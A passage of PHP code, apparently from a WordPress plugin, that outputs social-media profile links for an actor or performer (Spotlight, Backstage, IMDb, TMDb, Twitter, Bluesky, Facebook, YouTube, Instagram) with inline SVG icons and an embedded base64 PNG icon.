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"/></svg><span class="wp-block-social-link-label screen-reader-text">Spotlight</span></a> ';
    }
    if ($backstage) {
        $output .= '<a href="' . esc_url($backstage) . '" target="_blank" class="wp-block-social-link-anchor"><svg class="sonetsvg" title="Backstage" width="30" height="30" id="Layer_1" data-name="Layer 1" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 725.01 736.21"><title>Backstage</title><path d="M692.7,735.52H327.62C436,682,478.83,618.12,467.49,529.67c-10.38-80.88-70.15-142.42-158.68-160.47,106.88-29.63,165.58-94.82,158.34-206.38C462.14,85.51,404,24.4,315.54.69H692.7Z"></path><path d="M32.31.33H285.89V735.88H32.31Z"></path></svg><span class="wp-block-social-link-label screen-reader-text">Link</span></a>';
    }
    if ($imdb) {
        $output .= '<a href="' . esc_url($imdb) . '" class="wp-block-social-link-anchor"><?xml version="1.0" encoding="utf-8"?><svg class="sonetsvg" title="IMDb" width="30" height="30" version="1.1" id="Layer_1" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" x="0px" y="0px" viewBox="0 0 122.88 122.88" style="enable-background:new 0 0 122.88 122.88" xml:space="preserve"><title>IMDb</title><g><path fill="#F5C518" d="M18.43,0h86.02c10.18,0,18.43,8.25,18.43,18.43v86.02c0,10.18-8.25,18.43-18.43,18.43H18.43 C8.25,122.88,0,114.63,0,104.45l0-86.02C0,8.25,8.25,0,18.43,0L18.43,0z"/><path d="M24.96,78.72V44.16h-9.6v34.56H24.96L24.96,78.72z M45.36,44.16L43.2,60.24L42,51.6l-1.2-7.44l-12,0v34.56h8.16v-22.8 l3.36,22.8h6l3.12-23.28v23.28h8.16V44.16H45.36L45.36,44.16z M61.44,78.72V44.16h14.88c3.6,0,6.24,2.64,6.24,6v22.56 c0,3.36-2.64,6-6.24,6H61.44L61.44,78.72z M72.72,50.4l-2.16-0.24v22.56c1.2,0,2.16-0.24,2.4-0.72c0.48-0.48,0.48-1.92,0.48-4.32 V54.24v-2.88L72.72,50.4L72.72,50.4L72.72,50.4z M100.56,52.8h0.72c3.36,0,6.24,2.64,6.24,6v13.92c0,3.36-2.88,6-6.24,6l-0.72,0 c-1.92,0-3.84-0.96-5.04-2.64l-0.48,2.16H86.4V44.16h9.12V55.2C96.72,53.76,98.64,52.8,100.56,52.8L100.56,52.8z M98.64,69.6v-8.16 L98.4,58.8c-0.24-0.48-0.96-0.72-1.44-0.72c-0.48,0-1.2,0.24-1.44,0.72v13.68c0.24,0.48,0.96,0.72,1.44,0.72 c0.48,0,1.44-0.24,1.44-0.72L98.64,69.6L98.64,69.6z"/></g></svg><span class="wp-block-social-link-label screen-reader-text">IMDb</span></a>';
    }
    if ($tmdb) {
        $output .= '<a href="' . esc_url($tmdb) . '" class="wp-block-social-link-anchor"><?xml version="1.0" encoding="utf-8"?><svg xmlns="http://www.w3.org/2000/svg" width="30" height="30" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 185.04 133.4"><defs><style>.cls-1{fill:url(#linear-gradient);}</style><linearGradient id="linear-gradient" y1="66.7" x2="185.04" y2="66.7" gradientUnits="userSpaceOnUse"><stop offset="0" stop-color="#90cea1"/><stop offset="0.56" stop-color="#3cbec9"/><stop offset="1" stop-color="#00b3e5"/></linearGradient></defs><title>TMDb</title><g id="Layer_2" data-name="Layer 2"><g id="Layer_1-2" data-name="Layer 1"><path class="cls-1" d="M51.06,66.7h0A17.67,17.67,0,0,1,68.73,49h-.1A17.67,17.67,0,0,1,86.3,66.7h0A17.67,17.67,0,0,1,68.63,84.37h.1A17.67,17.67,0,0,1,51.06,66.7Zm82.67-31.33h32.9A17.67,17.67,0,0,0,184.3,17.7h0A17.67,17.67,0,0,0,166.63,0h-32.9A17.67,17.67,0,0,0,116.06,17.7h0A17.67,17.67,0,0,0,133.73,35.37Zm-113,98h63.9A17.67,17.67,0,0,0,102.3,115.7h0A17.67,17.67,0,0,0,84.63,98H20.73A17.67,17.67,0,0,0,3.06,115.7h0A17.67,17.67,0,0,0,20.73,133.37Zm83.92-49h6.25L125.5,49h-8.35l-8.9,23.2h-.1L99.4,49H90.5Zm32.45,0h7.8V49h-7.8Zm22.2,0h24.95V77.2H167.1V70h15.35V62.8H167.1V56.2h16.25V49h-24ZM10.1,35.4h7.8V6.9H28V0H0V6.9H10.1ZM39,35.4h7.8V20.1H61.9V35.4h7.8V0H61.9V13.2H46.75V0H39Zm41.25,0h25V28.2H88V21h15.35V13.8H88V7.2h16.25V0h-24Zm-79,49H9V57.25h.1l9,27.15H24l9.3-27.15h.1V84.4h7.8V49H29.45l-8.2,23.1h-.1L13,49H1.2Zm112.09,49H126a24.59,24.59,0,0,0,7.56-1.15,19.52,19.52,0,0,0,6.35-3.37,16.37,16.37,0,0,0,4.37-5.5A16.91,16.91,0,0,0,146,115.8a18.5,18.5,0,0,0-1.68-8.25,15.1,15.1,0,0,0-4.52-5.53A18.55,18.55,0,0,0,133.07,99,33.54,33.54,0,0,0,125,98H113.29Zm7.81-28.2h4.6a17.43,17.43,0,0,1,4.67.62,11.68,11.68,0,0,1,3.88,1.88,9,9,0,0,1,2.62,3.18,9.87,9.87,0,0,1,1,4.52,11.92,11.92,0,0,1-1,5.08,8.69,8.69,0,0,1-2.67,3.34,10.87,10.87,0,0,1-4,1.83,21.57,21.57,0,0,1-5,.55H121.1Zm36.14,28.2h14.5a23.11,23.11,0,0,0,4.73-.5,13.38,13.38,0,0,0,4.27-1.65,9.42,9.42,0,0,0,3.1-3,8.52,8.52,0,0,0,1.2-4.68,9.16,9.16,0,0,0-.55-3.2,7.79,7.79,0,0,0-1.57-2.62,8.38,8.38,0,0,0-2.45-1.85,10,10,0,0,0-3.18-1v-.1a9.28,9.28,0,0,0,4.43-2.82,7.42,7.42,0,0,0,1.67-5,8.34,8.34,0,0,0-1.15-4.65,7.88,7.88,0,0,0-3-2.73,12.9,12.9,0,0,0-4.17-1.3,34.42,34.42,0,0,0-4.63-.32h-13.2Zm7.8-28.8h5.3a10.79,10.79,0,0,1,1.85.17,5.77,5.77,0,0,1,1.7.58,3.33,3.33,0,0,1,1.23,1.13,3.22,3.22,0,0,1,.47,1.82,3.63,3.63,0,0,1-.42,1.8,3.34,3.34,0,0,1-1.13,1.2,4.78,4.78,0,0,1-1.57.65,8.16,8.16,0,0,1-1.78.2H165Zm0,14.15h5.9a15.12,15.12,0,0,1,2.05.15,7.83,7.83,0,0,1,2,.55,4,4,0,0,1,1.58,1.17,3.13,3.13,0,0,1,.62,2,3.71,3.71,0,0,1-.47,1.95,4,4,0,0,1-1.23,1.3,4.78,4.78,0,0,1-1.67.7,8.91,8.91,0,0,1-1.83.2h-7Z"/></g></g></svg><span class="wp-block-social-link-label screen-reader-text">TMDb</span></a>';
    }
	if ($spotlight || $backstage || $tmdb || $imdb ) {
		$output .= '<br />';
	}
    if ($twitter) {
        $output .= '<a href="' . esc_url($twitter) . '" target="_blank" class="wp-block-social-link-anchor"><svg width="40" height="40" viewBox="0 0 24 24" version="1.1" xmlns="http://www.w3.org/2000/svg" aria-hidden="true" focusable="false"><title>Twitter</title><path d="M22.23,5.924c-0.736,0.326-1.527,0.547-2.357,0.646c0.847-0.508,1.498-1.312,1.804-2.27 c-0.793,0.47-1.671,0.812-2.606,0.996C18.324,4.498,17.257,4,16.077,4c-2.266,0-4.103,1.837-4.103,4.103 c0,0.322,0.036,0.635,0.106,0.935C8.67,8.867,5.647,7.234,3.623,4.751C3.27,5.357,3.067,6.062,3.067,6.814 c0,1.424,0.724,2.679,1.825,3.415c-0.673-0.021-1.305-0.206-1.859-0.513c0,0.017,0,0.034,0,0.052c0,1.988,1.414,3.647,3.292,4.023 c-0.344,0.094-0.707,0.144-1.081,0.144c-0.264,0-0.521-0.026-0.772-0.074c0.522,1.63,2.038,2.816,3.833,2.85 c-1.404,1.1-3.174,1.756-5.096,1.756c-0.331,0-0.658-0.019-0.979-0.057c1.816,1.164,3.973,1.843,6.29,1.843 c7.547,0,11.675-6.252,11.675-11.675c0-0.178-0.004-0.355-0.012-0.531C20.985,7.47,21.68,6.747,22.23,5.924z" fill="#1DA1F2"></path></svg><span class="wp-block-social-link-label screen-reader-text">Twitter</span></a>';
    }
    if ($bsky) {
        $output .= '<a href="' . esc_url($bsky) . '" target="_blank" class="wp-block-social-link-anchor"><svg class="instasvg" height="30" version="1.1" id="Layer_1" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" x="0px" y="0px" viewBox="0 0 30.1 26.6" xml:space="preserve"><title>Blue Sky</title><path fill="#1185FE" d="M6.6,1.9c3.4,2.6,7.2,7.8,8.5,10.6c1.4-2.8,5.1-8.1,8.5-10.6c2.5-1.9,6.5-3.3,6.5,1.3c0,0.9-0.5,7.7-0.8,8.8 c-1.1,3.8-5,4.8-8.5,4.2c6.1,1,7.6,4.5,4.3,7.9c-6.3,6.5-9.1-1.6-9.8-3.7c-0.1-0.4-0.2-0.6-0.2-0.4c0-0.2-0.1,0-0.2,0.4 c-0.7,2.1-3.5,10.2-9.8,3.7c-3.3-3.4-1.8-6.9,4.3-7.9c-3.5,0.6-7.4-0.4-8.5-4.2C0.6,10.9,0,4.1,0,3.1C0-1.5,4.1,0,6.6,1.9L6.6,1.9z"/></svg><span class="wp-block-social-link-label screen-reader-text">Blue Sky</span></a>';
    }
    if ($facebook) {
        $output .= '<a href="' . esc_url($facebook) . '" target="_blank" class="wp-block-social-link-anchor"><svg width="40" height="40" style="top: 5px;position: relative;" viewBox="0 0 24 24" version="1.1" xmlns="http://www.w3.org/2000/svg" aria-hidden="true" focusable="false"><title>Facebook</title><path d="M12 2C6.5 2 2 6.5 2 12c0 5 3.7 9.1 8.4 9.9v-7H7.9V12h2.5V9.8c0-2.5 1.5-3.9 3.8-3.9 1.1 0 2.2.2 2.2.2v2.5h-1.3c-1.2 0-1.6.8-1.6 1.6V12h2.8l-.4 2.9h-2.3v7C18.3 21.1 22 17 22 12c0-5.5-4.5-10-10-10z" fill="#4267B2"></path></svg><span class="wp-block-social-link-label screen-reader-text">Facebook</span></a> ';
    }
    if ($youtube) {
        $output .= '<a href="' . esc_url($youtube) . '" class="wp-block-social-link-anchor"><svg width="40" height="40" style="top: 5px;position: relative;" viewBox="0 0 24 24" version="1.1" xmlns="http://www.w3.org/2000/svg" aria-hidden="true" focusable="false"><title>Youtube</title><path d="M21.8,8.001c0,0-0.195-1.378-0.795-1.985c-0.76-0.797-1.613-0.801-2.004-0.847c-2.799-0.202-6.997-0.202-6.997-0.202 h-0.009c0,0-4.198,0-6.997,0.202C4.608,5.216,3.756,5.22,2.995,6.016C2.395,6.623,2.2,8.001,2.2,8.001S2,9.62,2,11.238v1.517 c0,1.618,0.2,3.237,0.2,3.237s0.195,1.378,0.795,1.985c0.761,0.797,1.76,0.771,2.205,0.855c1.6,0.153,6.8,0.201,6.8,0.201 s4.203-0.006,7.001-0.209c0.391-0.047,1.243-0.051,2.004-0.847c0.6-0.607,0.795-1.985,0.795-1.985s0.2-1.618,0.2-3.237v-1.517 C22,9.62,21.8,8.001,21.8,8.001z M9.935,14.594l-0.001-5.62l5.404,2.82L9.935,14.594z" fill="#FF0000"></path></svg><span class="wp-block-social-link-label screen-reader-text">YouTube</span></a> ';
    }
    if ($instagram) {
        $output .= '<a href="' . esc_url($instagram) . '" class="wp-block-social-link-anchor"><svg width="30" height="30" viewBox="0 0 264.58 264.58" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><title>Instagram</title><defs><linearGradient id="a"><stop offset="0" stop-color="#ff005f"/><stop offset="1" stop-color="#fc01d8"/></linearGradient><linearGradient id="b"><stop offset="0" stop-color="#fc0"/><stop offset=".12" stop-color="#fc0"/><stop offset=".57" stop-color="#fe4a05"/><stop offset=".69" stop-color="#ff0f3f"/><stop offset="1" stop-color="#fe0657" stop-opacity="0"/></linearGradient><linearGradient id="c"><stop offset="0" stop-color="#fc0"/><stop offset="1" stop-color="#fc0" stop-opacity="0"/></linearGradient><linearGradient id="d"><stop offset="0" stop-color="#780cff"/><stop offset="1" stop-color="#820bff" stop-opacity="0"/></linearGradient><radialGradient id="e" cx="199.79" cy="628.44" r="52.35" fx="199.79" fy="628.44" gradientTransform="matrix(-3.11 .88 -.63 -2.24 1273.83 1356.06)" gradientUnits="userSpaceOnUse" xlink:href="#a"/><radialGradient id="f" cx="158.43" cy="578.09" r="52.35" fx="158.43" fy="578.09" gradientTransform="matrix(0 -4.03 4.28 0 -2404.05 924.09)" gradientUnits="userSpaceOnUse" xlink:href="#b"/><radialGradient id="g" cx="172.61" cy="600.69" r="65" fx="172.61" fy="600.69" gradientTransform="matrix(.67 -1.16 1.51 .88 -886.19 -65.98)" gradientUnits="userSpaceOnUse" xlink:href="#c"/><radialGradient id="h" cx="144.01" cy="51.34" r="67.08" fx="144.01" fy="51.34" gradientTransform="matrix(-2.4 .68 -.23 -.82 393.18 -44.55)" gradientUnits="userSpaceOnUse" xlink:href="#d"/></defs><rect width="264.58" height="264.58" rx="55" fill="url(#e)"/><rect width="264.58" height="264.58" rx="55" fill="url(#f)"/><rect width="264.58" height="264.58" rx="55" fill="url(#g)"/><rect width="264.58" height="264.58" rx="55" fill="url(#h)"/><path d="M132.29 33.97c-26.72 0-30.07.12-40.56.6-10.47.47-17.62 2.13-23.88 4.56-6.47 2.51-11.96 5.87-17.42 